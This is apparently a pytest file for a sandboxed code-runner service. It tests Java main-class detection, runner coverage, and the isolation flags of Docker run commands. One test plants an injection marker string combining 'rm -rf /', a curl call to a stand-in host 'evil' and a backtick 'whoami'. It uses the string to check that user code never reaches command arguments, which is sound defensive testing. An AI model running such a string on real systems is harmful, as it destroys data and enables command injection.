"""Runner configuration and sandbox command construction (no processes spawned)."""

from __future__ import annotations

import uuid
from pathlib import Path

import pytest

from app.config.settings import Settings
from app.services.process_manager import ProcessManager
from app.services.runners import RUNNERS, CommandContext, SourceError
from app.services.runners.java import detect_java_entry
from app.services.sandbox import ResourceLimits
from app.services.sandbox.docker_sandbox import DockerSandbox
from app.models.execution import Language


@pytest.mark.parametrize(
    ("code", "file_name", "main_class"),
    [
        ("public class Main { public static void main(String[] a) {} }", "Main.java", "Main"),
        ("public class Solution {\n public static void main(String[] args) {}\n}", "Solution.java", "Solution"),
        ("class Helper {}\nclass App { public static void main(String[] a){} }", "App.java", "App"),
        ("package com.acme;\npublic final class Tool { public static void main(String... a){} }",
         "Tool.java", "com.acme.Tool"),
        ('// public class Fake\npublic class Real { static String s = "class Nope"; '
         'public static void main(String[] a){} }', "Real.java", "Real"),
        ("import java.util.*;\npublic class Main {\n  static class Node {}\n"
         "  public static void main(String[] args) {}\n}", "Main.java", "Main"),
    ],
)
def test_java_entry_detection(code: str, file_name: str, main_class: str) -> None:
    assert detect_java_entry(code) == (file_name, main_class)


def test_java_without_main_is_a_source_error() -> None:
    with pytest.raises(SourceError):
        detect_java_entry("public class Main { }")


def test_all_languages_have_runners() -> None:
    assert set(RUNNERS) == set(Language)


def test_commands_never_contain_user_code() -> None:
    marker = "rm -rf / ; $(curl evil) `whoami`"
    ctx = CommandContext(workspace="/workspace")
    for lang, runner in RUNNERS.items():
        code = f"public class Main {{ public static void main(String[] a) {{ /* {marker} */ }} }}" \
            if lang is Language.JAVA else f"// {marker}"
        prepared = runner.prepare(code)
        argv = (runner.compile_argv(ctx, prepared) or []) + runner.run_argv(ctx, prepared)
        assert all(marker not in part for part in argv), lang


def test_docker_run_argv_applies_isolation_flags(tmp_path: Path) -> None:
    sandbox = DockerSandbox(Settings(workspace_root=tmp_path), ProcessManager())
    argv = sandbox.build_run_argv(
        name="n", execution_id=uuid.uuid4(), image="img", workspace=tmp_path, argv=["python3", "x.py"],
        limits=ResourceLimits(timeout_s=5, memory_mb=256, cpu=1, pids=64, output_limit_bytes=1024,
                              file_size_bytes=1024, workspace_writable=False),
    )
    joined = " ".join(argv)
    for flag in ["--network none", "--read-only", "--cap-drop ALL", "--security-opt no-new-privileges",
                 "--user 10001:10001", "--memory 256m", "--memory-swap 256m", "--pids-limit 64",
                 "--log-driver none", "--pull never", "--init", "timeout -s KILL 5"]:
        assert flag in joined, flag
    assert ",readonly" in joined  # run phase cannot modify the workspace
    assert "--privileged" not in joined and "docker.sock" not in joined
    assert not any(a.startswith("--env") and "SECRET" in a for a in argv)
